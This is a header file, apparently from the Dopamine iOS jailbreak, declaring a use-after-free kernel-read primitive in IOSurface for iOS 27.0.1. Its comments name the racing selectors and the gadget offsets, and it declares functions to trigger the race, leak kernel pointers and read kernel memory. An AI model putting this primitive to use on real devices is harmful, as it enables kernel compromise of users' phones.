//
//  IOSurfaceKRead.h
//  Dopamine
//
//  IOSurface UAF kread primitive for iOS 27.0.1 (CVE-2026-112477)
//  Race: sel 40 (add_notification_port, async) vs sel 37/39 (signal/notify)
//  Read gadget: UseCountPtr at offset 0xC0, displacement 0x14 (sel 16)
//

#ifndef IOSurfaceKRead_h
#define IOSurfaceKRead_h

#include <stdint.h>
#include <stdbool.h>
#include <mach/mach.h>
#import <IOSurface/IOSurfaceRef.h>
#import <Foundation/Foundation.h>

/* IOKit C declarations */
typedef mach_port_t io_connect_t;
typedef mach_port_t io_service_t;
typedef mach_port_t io_object_t;

#ifndef IO_OBJECT_NULL
#define IO_OBJECT_NULL 0
#endif

extern const mach_port_t kIOMasterPortDefault;
extern io_service_t IOServiceGetMatchingService(mach_port_t masterPort, CFDictionaryRef matching);
extern CFMutableDictionaryRef IOServiceMatching(const char *name);
extern kern_return_t IOServiceOpen(io_service_t service, task_port_t owningTask, uint32_t type, io_connect_t *connect);
extern kern_return_t IOServiceClose(io_connect_t connect);
extern kern_return_t IOObjectRelease(io_object_t object);
extern kern_return_t IOConnectCallMethod(mach_port_t connection, uint32_t selector,
    const uint64_t *input, uint32_t inputCnt,
    const void *inputStruct, size_t inputStructCnt,
    uint64_t *output, uint32_t *outputCnt,
    void *outputStruct, size_t *outputStructCnt);
extern kern_return_t IOConnectCallAsyncMethod(mach_port_t connection, uint32_t selector,
    mach_port_t wake_port, uint64_t *reference, uint32_t referenceCnt,
    const uint64_t *input, uint32_t inputCnt,
    const void *inputStruct, size_t inputStructCnt,
    uint64_t *output, uint32_t *outputCnt,
    void *outputStruct, size_t *outputStructCnt);
extern CFDataRef IOCFSerialize(CFTypeRef object, CFOptionFlags options);

// Initialize the IOSurface UAF kread primitive
int iosurface_uaf_init(void);

// Trigger the UAF race to corrupt the surface
int iosurface_uaf_trigger(void);

// Clean up
void iosurface_uaf_cleanup(void);

// Check if the UAF primitive is ready
bool iosurface_uaf_is_ready(void);

// Get the kernel pointer leak (if any)
uint64_t iosurface_get_kptr_leak(void);

// kreadbuf-compatible wrapper: reads kernel memory via UseCountPtr gadget
int iosurface_uaf_kreadbuf(uint64_t kaddr, void *output, size_t size);

// Discover ptov_table address (requires slide)
uint64_t iosurface_discover_ptov_table(void);

#endif /* IOSurfaceKRead_h */
